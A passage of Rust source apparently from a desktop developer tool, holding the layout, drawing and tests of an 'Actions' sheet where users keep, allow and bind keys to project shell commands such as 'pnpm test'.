                    return Outcome::Stay;
                }
                let Some(told) = &self.told else { return Outcome::Stay };
                let ticked: Vec<Action> = told.proposed.iter().filter(|p| self.ticks.contains(&p.id)).cloned().collect();
                let mut taken = vec![];
                let mut asks = vec![];
                for action in &ticked {
                    let key = self.free_key(&taken);
                    taken.extend(key);
                    asks.push(Self::adding(action, key));
                }
                if asks.is_empty() {
                    return Outcome::Stay;
                }
                // Each tick goes as its action comes into the list: those that
                // were not taken keep theirs.
                self.choose_name = ticked.first().map(|a| a.name.clone());
                self.ask(Spot::Keep, asks)
            }
            Spot::Add => self.add(),
            Spot::Opens => {
                let Some(action) = self.action() else { return Outcome::Stay };
                let words = editing(action, [if action.opens { "--no-opens" } else { "--opens" }.into()]);
                self.ask(Spot::Opens, vec![words])
            }
            Spot::Allow | Spot::Deny => {
                let Some(action) = self.action() else { return Outcome::Stay };
                // Allow says what the sheet shows: what the file says
                // otherwise since is not allowed.
                let mut words = vec![if spot == Spot::Allow { "allow" } else { "deny" }.to_owned(), action.id.clone()];
                if spot == Spot::Allow && !action.hash.is_empty() {
                    words.extend(["--shown".to_owned(), action.hash.clone()]);
                }
                self.ask(Spot::Select(Choice::When), vec![words])
            }
            Spot::Remove => {
                self.removing = true;
                Outcome::Stay
            }
            Spot::RemoveNo => {
                self.removing = false;
                Outcome::Stay
            }
            Spot::RemoveYes => {
                // Only as the answer to the question while it is asked.
                if !std::mem::take(&mut self.removing) {
                    return Outcome::Stay;
                }
                let Some(action) = self.action() else { return Outcome::Stay };
                let words = vec!["remove".into(), action.id.clone()];
                self.ask(Spot::Remove, vec![words])
            }
            Spot::Setup => Outcome::Setup,
            Spot::Retry => self.ask(Spot::Retry, vec![vec![]]),
            Spot::Field(_) | Spot::Select(_) | Spot::More | Spot::Tick(_) => Outcome::Stay,
        }
    }

    /// The new action, or the proposal chosen, is kept.
    fn add(&mut self) -> Outcome {
        if let Some(proposal) = self.proposal().cloned() {
            let key = self.free_key(&[]);
            self.choose_name = Some(proposal.name.clone());
            return self.ask(Spot::Keep, vec![Self::adding(&proposal, key)]);
        }
        // Pressed twice: it is on its way.
        if self.flying > 0 && self.keeping == Some(Spot::Add) {
            return Outcome::Stay;
        }
        let (name, command) = (self.name.value.trim().to_owned(), self.command.value.trim().to_owned());
        if name.is_empty() || command.is_empty() {
            self.says = Some(if name.is_empty() { "Give it a name: what the button says." } else { "Give it a command: what it runs." }.into());
            self.focus = Some(if name.is_empty() { Field::Name } else { Field::Command });
            return Outcome::Stay;
        }
        // Its computer would put it in the place of the one of that name.
        let taken = self.told.as_ref().is_some_and(|t| t.actions.list.iter().any(|a| !a.setup() && a.name.eq_ignore_ascii_case(&name)));
        if taken {
            self.says = Some(format!("This project has an action called {name} already."));
            self.focus = Some(Field::Name);
            return Outcome::Stay;
        }
        let (icon, opens) = crate::projects::actions::icon_of(&name);
        let action = Action { name: name.clone(), command, icon: icon.to_owned(), opens, ..Action::default() };
        let key = self.free_key(&[]);
        self.focus = None;
        self.choose_name = Some(name);
        self.ask(Spot::Add, vec![Self::adding(&action, key)])
    }

    fn lay_out(&self, (width, height): (usize, usize), scale: f64) -> Layout {
        let p = |n: f64| px(n, scale);
        let (w, h) = (width as i32, height as i32);
        let sheet_w = p(WIDE).min(w - p(32.)).max(p(320.).min(w));
        let sheet_h = p(HIGH).min(h - p(32.)).max(p(300.).min(h));
        let sheet = Rect { x: (w - sheet_w) / 2, y: (h - sheet_h) / 2, width: sheet_w, height: sheet_h };
        let head = self.with_head(|head| shared::head_at(Rect { height: p(head.high()), ..sheet }, head, scale));
        let mut l = Layout { sheet, head, notice: None, list: Rect::default(), view: Rect::default(), top: 0, end: 0, rows: vec![], spots: vec![], words: vec![], icons: vec![], listed: (0, 0) };
        for &(part, r) in &l.head.spots.parts {
            if let Some(spot) = self.head_spot(part) {
                l.spots.push((spot, r));
            }
        }
        let mut top = l.head.rect.y + l.head.rect.height;
        // The repository's file that cannot be read, said under the head.
        if let Some(words) = self.broken() {
            let notice = shared::notice_at(Rect { y: top, height: p(shared::NOTICE), ..sheet }, &shared::Notice { tone: Tone::Bad, words: &words, ..shared::Notice::default() }, scale);
            top = notice.rect.y + notice.rect.height;
            l.notice = Some(notice);
        }
        top += p(UNDER_HEAD);
        let list_w = crate::between(sheet.width * 34 / 100, p(180.), p(280.));
        let list = Rect { x: sheet.x + p(12.), y: top, width: list_w - p(12.), height: sheet.y + sheet.height - top - p(12.) };
        l.list = list;
        if let Some(told) = &self.told {
            self.lay_out_list(&mut l, told, scale);
        }
        l.listed = (l.words.len(), l.icons.len());
        // The form.
        let x = list.x + list.width + p(MARGIN);
        let detail = Rect { x, y: top, width: sheet.x + sheet.width - p(MARGIN) - x, height: list.height };
        self.lay_out_form(&mut l, detail, scale);
        l
    }

    /// The rows of the list: the actions, New Action, and under them what
    /// the project's files propose. There can be more of them than the list
    /// has room for: it is scrolled then, and what is chosen is in sight.
    fn lay_out_list(&self, l: &mut Layout, told: &Told, scale: f64) {
        let p = |n: f64| px(n, scale);
        let (list, row, new_h) = (l.list, p(ROW), p(34.));
        // Over the names of what was found, and under their caption.
        let (over, caption) = (p(12.), p(18.));
        let keep_h = if self.ticks.is_empty() { 0 } else { p(40.) };
        let view = Rect { height: (list.height - keep_h).max(0), ..list };
        let own = told.actions.list.len() as i32 * row;
        let found = own + new_h + over + caption;
        let full = if told.proposed.is_empty() { own + new_h } else { found + told.proposed.len() as i32 * row };
        let end = (full - view.height).max(0);
        let nth = |list: &[Action], id: &str| list.iter().position(|a| a.id == id).map(|at| at as i32 * row);
        let chosen = match &self.chosen {
            Some(Chosen::Action(id)) => nth(&told.actions.list, id).map(|y| (y, row)),
            Some(Chosen::Proposal(id)) => nth(&told.proposed, id).map(|y| (found + y, row)),
            Some(Chosen::New) => Some((own, new_h)),
            None => None,
        };
        let mut top = crate::between(p(self.top), 0, end);
        if let Some((y, high)) = chosen.filter(|_| self.follows) {
            top = top.min(y).max(y + high - view.height);
        }
        (l.view, l.top, l.end) = (view, top, end);
        let at = |y: i32, height: i32| Some(Rect { x: list.x, y: view.y - top + y, width: list.width, height }).filter(|r| r.y < view.y + view.height && r.y + r.height > view.y);
        // Its part in sight, where a press finds it.
        let seen = |r: Rect| {
            let (y, bottom) = (r.y.max(view.y), (r.y + r.height).min(view.y + view.height));
            Rect { y, height: (bottom - y).max(0), ..r }
        };
        let two = |l: &mut Layout, r: Rect, name: &str, second: String| {
            let x = r.x + p(36.);
            let room = r.x + r.width - p(8.) - x;
            l.words.push((name.to_owned(), Rect { x, y: r.y + p(6.), width: room, height: p(18.) }, Style::Message, Ink::Label));
            l.words.push((second, Rect { x, y: r.y + p(24.), width: room, height: p(16.) }, Style::Note, Ink::Tertiary));
        };
        for (n, action) in told.actions.list.iter().enumerate() {
            let Some(r) = at(n as i32 * row, row) else { continue };
            l.rows.push((Spot::Row(action.id.clone()), r));
            l.spots.push((Spot::Row(action.id.clone()), seen(r)));
            l.icons.push((action.glyph(), Rect { x: r.x + p(10.), width: p(18.), ..r }, Ink::Secondary));
            let mut second = first_line(&action.command);
            second.push_str(match action.source.as_str() {
                "setup" => " · setup",
                "repository" => " · repository",
                _ => "",
            });
            two(l, r, &action.name, second);
        }
        if let Some(r) = at(own, new_h) {
            l.rows.push((Spot::New, r));
            l.spots.push((Spot::New, seen(r)));
            l.icons.push((Icon::Plus, Rect { x: r.x + p(10.), width: p(18.), ..r }, Ink::Secondary));
            l.words.push(("New Action".into(), Rect { x: r.x + p(36.), width: r.width - p(44.), ..r }, Style::Message, Ink::Secondary));
        }
        if let Some(r) = at(own + new_h + over, p(14.)).filter(|_| !told.proposed.is_empty()) {
            l.words.push(("Found in the project".into(), Rect { x: r.x + p(10.), width: r.width - p(10.), ..r }, Style::Caption, Ink::Tertiary));
        }
        for (n, proposal) in told.proposed.iter().enumerate() {
            let Some(r) = at(found + n as i32 * row, row) else { continue };
            l.rows.push((Spot::Proposal(proposal.id.clone()), r));
            l.spots.push((Spot::Proposal(proposal.id.clone()), seen(r)));
            let tick = Rect { x: r.x + p(6.), y: r.y + p(11.), width: p(24.), height: p(24.) };
            l.spots.push((Spot::Tick(proposal.id.clone()), seen(tick)));
            let on = self.ticks.contains(&proposal.id);
            l.icons.push((if on { Icon::Check } else { Icon::Unchecked }, tick, if on { Ink::Ticked } else { Ink::Secondary }));
            two(l, r, &proposal.name, format!("{} · {}", first_line(&proposal.command), proposal.from));
        }
        if !self.ticks.is_empty() {
            l.spots.push((Spot::Keep, Rect { x: list.x + p(6.), y: list.y + list.height - p(32.), width: list.width - p(12.), height: p(30.) }));
        }
    }

    fn lay_out_form(&self, l: &mut Layout, r: Rect, scale: f64) {
        let p = |n: f64| px(n, scale);
        let mut y = r.y;
        // A field's label: a word as it is written, in the secondary ink,
        // at the size of Settings' group headings. Nothing is in capitals
        // but a key cap.
        let caption = |l: &mut Layout, y: &mut i32, x: i32, width: i32, words: &str| {
            l.words.push((words.to_owned(), Rect { x, y: *y, width, height: p(14.) }, Style::Caption, Ink::Secondary));
            *y += p(18.);
        };
        // A note under its control: on a second line where one is too
        // narrow for it, never cut.
        let note = |l: &mut Layout, y: &mut i32, x: i32, width: i32, words: &str, ink: Ink| {
            let (first, second) = two_lines(words, width, scale);
            l.words.push((first.to_owned(), Rect { x, y: *y + p(3.), width, height: p(16.) }, Style::Note, ink));
            if let Some(second) = second {
                l.words.push((second.to_owned(), Rect { x, y: *y + p(19.), width, height: p(16.) }, Style::Note, ink));
                *y += p(16.);
            }
            *y += p(26.);
        };
        if self.told.is_none() {
            let words = if self.flying > 0 { "Reading the project’s actions…" } else { "" };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Message, Ink::Secondary));
            if let Some(says) = &self.says {
                l.words.push((says.clone(), Rect { x: r.x, y: y + p(24.), width: r.width, height: p(18.) }, Style::Note, Ink::Blocked));
                l.spots.push((Spot::Retry, Rect { x: r.x, y: y + p(50.), width: p(90.), height: p(28.) }));
            }
            return;
        }
        if let Some(says) = &self.says {
            let (first, second) = two_lines(says, r.width, scale);
            let mut at = Rect { x: r.x, y: r.y + r.height - p(18.), width: r.width, height: p(16.) };
            if let Some(second) = second {
                l.words.push((second.to_owned(), at, Style::Note, Ink::Blocked));
                at.y -= p(16.);
            }
            l.words.push((first.to_owned(), at, Style::Note, Ink::Blocked));
        }
        // A proposal: what it would be, and Keep.
        if let Some(proposal) = self.proposal() {
            l.icons.push((proposal.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
            l.words.push((proposal.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(31.);
            note(l, &mut y, r.x, r.width, &format!("Found in {}. Nothing runs until you keep it, and then only when you press it{}.", proposal.from, when_words(&proposal.when)), Ink::Secondary);
            y += p(7.);
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&proposal.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            y += p(36.);
            l.spots.push((Spot::Add, Rect { x: r.x, y, width: p(140.), height: p(30.) }));
            return;
        }
        // A new action: its name and command. The head's Add Action, as
        // Return does, keeps it.
        if self.chosen == Some(Chosen::New) {
            l.words.push(("New Action".into(), Rect { x: r.x, y, width: r.width, height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(40.);
            for (field, title, says) in [(Field::Name, "Name", None), (Field::Command, "Command", Some(COMMAND_SAYS))] {
                caption(l, &mut y, r.x, r.width, title);
                l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
                y += p(FIELD);
                match says {
                    Some(says) => note(l, &mut y, r.x, r.width, says, Ink::Tertiary),
                    None => y += p(BETWEEN),
                }
            }
            return;
        }
        let Some(action) = self.action() else {
            let words = if self.told.as_ref().is_some_and(|t| t.proposed.is_empty()) { "This project has no actions yet: New Action adds one." } else { "Tick what this project runs, then Keep." };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Message, Ink::Secondary));
            return;
        };
        // Its icon and name. The setup's state and a repository's own
        // moment are said in the head, with their buttons.
        l.icons.push((action.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
        l.words.push((action.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
        y += p(40.);
        if action.setup() {
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&action.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            return;
        }
        // A label says what its control is; a sentence only what it
        // cannot: where the command runs, and whose action a key runs.
        for (field, title, says) in [(Field::Name, "Name", None), (Field::Command, "Command", Some(COMMAND_SAYS))] {
            caption(l, &mut y, r.x, r.width, title);
            l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
            y += p(FIELD);
            match says {
                Some(says) => note(l, &mut y, r.x, r.width, says, Ink::Tertiary),
                None => y += p(BETWEEN),
            }
        }
        // Two choices to a row.
        let half = (r.width - p(16.)) / 2;
        let key_says = self.key_says(action);
        for pair in [[(Choice::Icon, "Icon", None), (Choice::Key, "Key", key_says.as_deref())], [(Choice::When, "Runs", None), (Choice::Kept, "Kept", None)]] {
            let mut bottom = y;
            for (at, (choice, title, says)) in pair.into_iter().enumerate() {
                let x = r.x + at as i32 * (half + p(16.));
                let mut yy = y;
                caption(l, &mut yy, x, half, title);
                l.spots.push((Spot::Select(choice), Rect { x, y: yy, width: half, height: p(FIELD) }));
                yy += p(FIELD);
                match says {
                    Some(says) => note(l, &mut yy, x, half, says, Ink::Blocked),
                    None => yy += p(BETWEEN),
                }
                bottom = bottom.max(yy);
            }
            y = bottom;
        }
        let opens = Rect { x: r.x, y, width: r.width, height: p(24.) };
        l.spots.push((Spot::Opens, opens));
        l.icons.push((if action.opens { Icon::Check } else { Icon::Unchecked }, Rect { x: r.x, width: p(20.), ..opens }, if action.opens { Ink::Ticked } else { Ink::Secondary }));
        l.words.push(("Open its address in the browser when it is up".into(), Rect { x: r.x + p(28.), width: r.width - p(28.), ..opens }, Style::Message, Ink::Label));
    }

    /// Words a button says.
    fn button_words(&self, spot: &Spot) -> String {
        match spot {
            Spot::Keep => format!("Keep {} Ticked", self.ticks.len()),
            Spot::Add => "Keep This Action".into(),
            Spot::Main => "Add Action".into(),
            Spot::Allow => "Allow".into(),
            Spot::Deny => "Stop Allowing".into(),
            Spot::RemoveYes => "Remove".into(),
            Spot::RemoveNo => "Cancel".into(),
            Spot::Setup => "Edit Setup…".into(),
            Spot::Retry => "Try Again".into(),
            _ => String::new(),
        }
    }

    /// What a control of the form says.
    fn select_words(&self, choice: Choice) -> (Option<Icon>, String) {
        let Some(action) = self.action() else { return (None, String::new()) };
        match choice {
            Choice::Icon => (Some(action.glyph()), icon_name(&action.icon).to_owned()),
            Choice::Key if action.key == 0 => (None, "None".into()),
            Choice::Key => (None, key_words(action.key)),
            Choice::When => (None, WHEN.iter().find(|(w, ..)| *w == action.when).map_or("When Pressed", |(_, title, _)| title).to_owned()),
            Choice::Kept => (None, if action.shared() { "In the Repository" } else { "On This Computer" }.to_owned()),
            Choice::More => (None, String::new()),
        }
    }

    pub fn draw(&self, size: (usize, usize), scale: f64, theme: &Theme, marks: &mut Vec<Mark<'_>>) -> Option<Rect> {
        let l = self.lay_out(size, scale);
        let c = &theme.chrome;
        let mut p = Paint { marks, scale };
        the::page(&mut p, size, l.sheet, theme);
        let over = |r: &Rect| self.pointer.is_some_and(|(x, y)| r.contains(x, y));
        // The head, lit where the pointer is and as it is pressed.
        let part_of = |spot: &Spot| l.head.spots.parts.iter().find(|(part, _)| self.head_spot(*part).as_ref() == Some(spot)).map(|(part, _)| *part);
        let lit = shared::Lit {
            hover: self.pointer.and_then(|(x, y)| l.head.spots.at(x as i32, y as i32)),
            pressed: self.held.as_ref().and_then(part_of),
            keys: None,
        };
        self.with_head(|head| shared::head(&mut p, &l.head, head, lit, theme, &mut shared::quiet));
        if let (Some(laid), Some(words)) = (&l.notice, self.broken()) {
            shared::notice(&mut p, laid, &shared::Notice { tone: Tone::Bad, words: &words, ..shared::Notice::default() }, shared::Lit::default(), theme, &mut shared::quiet);
        }
        // The list, within its view: rows chosen and under the pointer, under
        // their words.
        let (words, icons) = (l.words.split_at(l.listed.0), l.icons.split_at(l.listed.1));
        p.marks.push(Mark::Clip(Some(l.view)));
        for (spot, r) in &l.rows {
            let chosen = match spot {
                Spot::Row(id) => self.chosen == Some(Chosen::Action(id.clone())),
                Spot::Proposal(id) => self.chosen == Some(Chosen::Proposal(id.clone())),
                _ => self.chosen == Some(Chosen::New),
            };
            if chosen || (over(r) && over(&l.view)) {
                p.fill(*r, scale::HIGHLIGHT, theme.over());
            }
        }
        draw_words(&mut p, words.0, icons.0, theme);
        p.marks.push(Mark::Clip(None));
        let mut caret = None;
        for (spot, r) in &l.spots {
            match spot {
                Spot::Field(field) => {
                    let focused = self.focus == Some(*field);
                    let inner = the::field(&mut p, *r, State::REST.focused(focused), theme);
                    let text = if *field == Field::Name { &self.name } else { &self.command };
                    let hint = if *field == Field::Name { "Test" } else { "pnpm test" };
                    if let Some(at) = text.paint_in(face(*field), &mut p, theme, inner, focused, hint) {
                        caret = Some(at);
                    }
                }
                Spot::Select(choice) => {
                    let (icon, words) = self.select_words(*choice);
                    match icon {
                        // The window's select, with the mark it chooses
                        // before its words.
                        Some(icon) => {
                            the::select(&mut p, *r, "", State::hover(over(r)), theme);
                            let x = r.x + p.px(11.);
                            p.sized(Rect { x, width: p.px(15.), ..*r }, icon, 14., c.label);
                            p.text(Rect { x: x + p.px(21.), width: r.x + r.width - p.px(28.) - x - p.px(21.), ..*r }, &words, Style::Quiet, Align::Start, c.label);
                        }
                        None => the::select(&mut p, *r, &words, State::hover(over(r)), theme),
                    }
                }
                // Plain: Add Action in the head is the sheet's one blue.
                Spot::Keep | Spot::Add | Spot::Retry => {
                    let words = self.button_words(spot);
                    let state = State { hover: over(r), pressed: self.held.as_ref() == Some(spot), ..State::REST };
                    the::button(&mut p, *r, &words, None, Kind::Plain, state, theme);
                }
                _ => {}
            }
        }
        draw_words(&mut p, words.1, icons.1, theme);
        // Saved, beside what was kept, for a moment.
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            p.saved(r, theme);
        }
        caret
    }

    /// Where Saved goes: at the end of the caption over what was kept.
    fn saved_place(&self, l: &Layout, spot: &Spot, scale: f64) -> Option<Rect> {
        let r = l.spots.iter().find(|(s, _)| s == spot).map(|(_, r)| *r)?;
        let wide = card::saved_wide(scale);
        Some(Rect { x: r.x + r.width - wide, y: r.y - px(18., scale), width: wide, height: px(14., scale) })
    }

    pub fn describe(&self, size: (usize, usize), scale: f64) -> String {
        let l = self.lay_out(size, scale);
        let mut out = String::new();
        let _ = writeln!(out, "actions-page sheet {}{}", l.sheet, if self.flying > 0 { " waiting" } else { "" });
        for (spot, r) in &l.spots {
            let _ = match spot {
                Spot::Close => writeln!(out, "actions-button close {r}"),
                Spot::More => writeln!(out, "actions-button more {r}"),
                Spot::Row(id) => {
                    let action = self.told.as_ref().and_then(|t| t.actions.by_id(id));
                    let chosen = if self.chosen == Some(Chosen::Action(id.clone())) { " chosen" } else { "" };
                    writeln!(out, "actions-row {id} {r}{chosen} | {}", action.map_or("", |a| a.name.as_str()))
                }
                Spot::Proposal(id) => {
                    let ticked = if self.ticks.contains(id) { "ticked" } else { "unticked" };
                    let name = self.told.as_ref().and_then(|t| t.proposed.iter().find(|p| &p.id == id)).map_or("", |a| a.name.as_str());
                    writeln!(out, "actions-proposal {id} {r} {ticked} | {name}")
                }
                Spot::Tick(id) => writeln!(out, "actions-tick {id} {r}"),
                Spot::New => writeln!(out, "actions-button new {r}"),
                Spot::Field(field) => {
                    let (name, text) = if *field == Field::Name { ("name", &self.name) } else { ("command", &self.command) };
                    let focused = if self.focus == Some(*field) { " focused" } else { "" };
                    writeln!(out, "actions-field {name} {r}{focused}{} | {}", text.describe(), text.value)
                }
                Spot::Select(choice) => {
                    let name = match choice {
                        Choice::Icon => "icon",
                        Choice::Key => "key",
                        Choice::When => "runs",
                        Choice::Kept => "kept",
                        Choice::More => "more",
                    };
                    writeln!(out, "actions-select {name} {r} | {}", self.select_words(*choice).1)
                }
                Spot::Opens => writeln!(out, "actions-opens {r} {}", self.action().is_some_and(|a| a.opens)),
                other => writeln!(out, "actions-button {} {r} | {}", self.button_words(other).to_lowercase().replace(' ', "-").trim_end_matches('…'), self.button_words(other)),
            };
        }
        // The head's words: its name, the project, the chosen action's
        // state, or the question it asks.
        for &(part, r) in &l.head.spots.parts {
            let name = match part {
                shared::Part::Name => "name",
                shared::Part::Number => "project",
                shared::Part::Bit(_) => "state",
                shared::Part::Words => "asks",
                _ => continue,
            };
            let _ = writeln!(out, "actions-head {name} {r} | {}", l.head.shown(part).unwrap_or(""));
        }
        if let Some(laid) = &l.notice {
            let _ = writeln!(out, "actions-notice {} | {}", laid.rect, laid.shown);
        }
        for (words, r, ..) in &l.words {
            let _ = writeln!(out, "actions-words {r} | {words}");
        }
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            let _ = writeln!(out, "actions-saved {r}");
        }
        out
    }
}

const COMMAND_SAYS: &str = "Runs in the workspace’s folder in your shell, as you would type it.";
/// The air under a control with no sentence under it.
const BETWEEN: f64 = 14.;
/// The setup's state and a repository's own moment, as the head says them.
const SETUP_ON: &str = "Runs in each new workspace before its agent starts";
const SETUP_OFF: &str = "Is off: new workspaces start without it";
const ALLOWED: &str = "You allowed it to run by itself";
const WAITS: &str = "From the repository: it runs by itself only once you allow it";
/// The tip of a proposal's tick.
const TICK_TIP: &str = "Tick to Keep";

/// The moments, as the file says them, as the form names them, and as a
/// sentence ends with them.
const WHEN: [(&str, &str, &str); 3] = [
    ("", "When Pressed", ""),
    ("made", "When a Workspace Is Made", ", and in each new workspace"),
    ("deleting", "Before a Workspace Is Deleted", ", and before a workspace is deleted"),
];

fn when_words(when: &str) -> &'static str {
    WHEN.iter().find(|(w, ..)| *w == when).map_or("", |(.., words)| words)
}

/// The form's fields, as `Page::filled` holds them.
const FIELDS: [Field; 2] = [Field::Name, Field::Command];

/// A note's words in one line, or in two where `width` is too narrow for
/// them: a sentence to each, if they fit so.
fn two_lines(words: &str, width: i32, scale: f64) -> (&str, Option<&str>) {
    let fits = |w: &str| (Style::Note.wide(w) * scale).ceil() as i32 <= width;
    if fits(words) {
        return (words, None);
    }
    let ends: Vec<usize> = words.match_indices(' ').map(|(at, _)| at).filter(|&at| fits(&words[..at])).collect();
    let sentence = ends.iter().rev().find(|&&at| words[..at].ends_with('.') && fits(&words[at + 1..]));
    sentence.or(ends.last()).map_or((words, None), |&at| (&words[..at], Some(&words[at + 1..])))
}

/// Draws words and icons of the sheet, each in its place.
fn draw_words(p: &mut Paint<'_, '_>, words: &[(String, Rect, Style, Ink)], icons: &[(Icon, Rect, Ink)], theme: &Theme) {
    for (icon, r, ink) in icons {
        // A tick is the window's check box.
        if matches!(icon, Icon::Check | Icon::Unchecked) {
            let side = p.px(scale::CHECK);
            let square = Rect { x: r.x + (r.width - side) / 2, y: r.y + (r.height - side) / 2, width: side, height: side };
            the::check(p, square, *ink == Ink::Ticked, State::REST, theme);
        } else {
            p.sized(*r, *icon, 15., ink_of(*ink, theme));
        }
    }
    for (words, r, style, ink) in words {
        p.text(*r, &visible(words), *style, Align::Start, ink_of(*ink, theme));
    }
}

/// Whether `action` is the new one of this name and command.
fn says(action: &Action, (name, command): &(String, String)) -> bool {
    action.name.eq_ignore_ascii_case(name.trim()) && action.command == command.trim()
}

/// Whether `action` given `key` takes it from `other`: one's own key wins
/// over a repository's anyway, and the repository keeps it for the team.
fn takes(action: &Action, other: &Action, key: u8) -> bool {
    other.key == key && other.id != action.id && !(other.shared() && !action.shared())
}

/// The words that change `action`: by its id, a repository's with what
/// the sheet shows of it.
fn editing(action: &Action, rest: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut words = vec!["edit".to_owned(), action.id.clone()];
    if action.shared() && !action.hash.is_empty() {
        words.extend(["--shown".to_owned(), action.hash.clone()]);
    }
    words.extend(rest);
    words
}

/// How a key of an action is written.
pub(crate) fn key_words(key: u8) -> String {
    if cfg!(target_os = "linux") { format!("Ctrl+Alt+{key}") } else { format!("⌃⌘{key}") }
}

fn first_line(command: &str) -> String {
    let mut lines = command.lines();
    let first = lines.next().unwrap_or_default().to_owned();
    if lines.next().is_some() { first + " …" } else { first }
}

fn face(field: Field) -> Style {
    if field == Field::Command { Style::Mono } else { Style::Quiet }
}

fn px(n: f64, scale: f64) -> i32 {
    (n * scale).round() as i32
}

fn ink_of(ink: Ink, theme: &Theme) -> Rgb {
    let c = &theme.chrome;
    match ink {
        Ink::Label | Ink::Ticked => c.label,
        Ink::Secondary => c.secondary,
        Ink::Tertiary => c.tertiary,
        Ink::Blocked => theme.status_label("blocked"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const TOLD: &str = r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","icon":"play","key":1,"opens":true,"source":"own","on":true},{"id":"test","name":"Test","command":"pnpm test","icon":"test","key":2,"source":"repository","when":"made","on":false}],"last":"dev","proposed":[{"id":"lint","name":"Lint","command":"pnpm lint","icon":"lint","from":"package.json"},{"id":"build","name":"Build","command":"pnpm build","icon":"build","from":"package.json"}],"file":".moonship/actions.json"}"#;

    fn page() -> Page {
        let mut page = Page::new("/w/orbit".into(), "orbit".into(), None, None);
        page.told(TOLD);
        page
    }

    fn middle(r: Rect) -> (f64, f64) {
        (f64::from(r.x + r.width / 2), f64::from(r.y + r.height / 2))
    }

    #[test]
    fn the_head_names_the_project_holds_add_action_and_asks_there_and_its_icons_have_tips() {
        let (size, scale) = ((3472, 2200), 2.);
        let mut page = page();
        let spot = |l: &Layout, spot: Spot| l.spots.iter().find(|(s, _)| *s == spot).map(|(_, r)| *r);
        // A repository's own moment that waits: its state in the head, and
        // Allow beside it.
        page.chosen = Some(Chosen::Action("test".into()));
        let l = page.lay_out(size, scale);
        assert_eq!((l.head.shown(shared::Part::Name), l.head.shown(shared::Part::Number), l.head.shown(shared::Part::Bit(0))), (Some("Actions"), Some("orbit"), Some(WAITS)));
        assert_eq!(spot(&l, Spot::Allow), l.head.spots.rect(shared::Part::Plain(0)));
        assert!(spot(&l, Spot::Main).is_some() && spot(&l, Spot::More).is_some());
        // Its icons say what they are.
        assert_eq!(page.tip(size, scale, middle(spot(&l, Spot::Close).unwrap()).0, middle(spot(&l, Spot::Close).unwrap()).1).as_deref(), Some(the::CLOSE_TIP));
        assert_eq!(page.tip(size, scale, middle(spot(&l, Spot::More).unwrap()).0, middle(spot(&l, Spot::More).unwrap()).1).as_deref(), Some("More"));
        let tick = spot(&l, Spot::Tick("lint".into())).unwrap();
        assert_eq!(page.tip(size, scale, middle(tick).0, middle(tick).1).as_deref(), Some(TICK_TIP));
        // Remove is in "…", and its question stands in the head.
        page.chosen = Some(Chosen::Action("dev".into()));
        assert_eq!(page.more_menu(&page.lay_out(size, scale)), [("Remove Action…".to_owned(), "remove".to_owned(), false)]);
        assert!(matches!(page.chosen(Choice::More, "remove"), Outcome::Stay));
        let l = page.lay_out(size, scale);
        assert_eq!(l.head.shown(shared::Part::Words), Some("Remove Dev? Its key goes with it."));
        assert_eq!(spot(&l, Spot::RemoveYes), l.head.spots.rect(shared::Part::Go));
        let Outcome::Ask(asks) = page.press(Spot::RemoveYes) else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["remove", "dev"]]);
    }

    #[test]
    fn what_a_note_or_a_refusal_says_stands_whole_on_two_lines() {
        let scale = 2.;
        let mut page = page();
        page.press(Spot::Proposal("lint".into()));
        let (found, rest) = ("Found in package.json.", "Nothing runs until you keep it, and then only when you press it.");
        // In the widest window with no room for the note on one line: the
        // letters of each system have a width of their own.
        let needs = Style::Note.wide(&format!("{found} {rest}")) * scale;
        let note = |wide: usize| {
            let l = page.lay_out((wide, 2200), scale);
            let at = l.words.iter().position(|(words, ..)| words.starts_with(found)).unwrap();
            (l, at)
        };
        let wide = (1200..=3472).rev().find(|&wide| { let (l, at) = note(wide); f64::from(l.words[at].1.width) < needs }).unwrap();
        let (l, at) = note(wide);
        let cut = l.words.iter().any(|(words, r, style, _)| *style == Style::Note && r.x > l.list.x + l.list.width && style.wide(words) * scale > f64::from(r.width));
        assert!(!cut, "{:?}", l.words);
        let ((_, first, ..), (words, second, ..)) = (&l.words[at], &l.words[at + 1]);
        assert_eq!(words, rest);
        assert_eq!((second.x, second.y), (first.x, first.y + 32));
        // A refusal's last line is at the foot, where one of a line is.
        page.refused(".moonship/actions.json cannot be read: correct it or take it away, and Moonship writes it again. It writes nothing over it.".into(), None);
        let l = page.lay_out((wide, 2200), scale);
        let said: Vec<_> = l.words.iter().filter(|(.., ink)| *ink == Ink::Blocked).collect();
        assert_eq!(said.len(), 2, "{said:?}");
        assert!(said.iter().all(|(words, r, style, _)| style.wide(words) * scale <= f64::from(r.width)), "{said:?}");
        assert!(said.iter().map(|(_, r, ..)| r.y + r.height).max().unwrap() <= l.list.y + l.list.height, "{said:?}");
    }

    #[test]
    fn add_action_opens_a_new_action_and_on_it_keeps_what_was_typed() {
        // Opened on a new action, it stays on it once the list is read.
        let mut new = Page::new("/w/orbit".into(), "orbit".into(), Some(Chosen::New), None);
        new.told(TOLD);
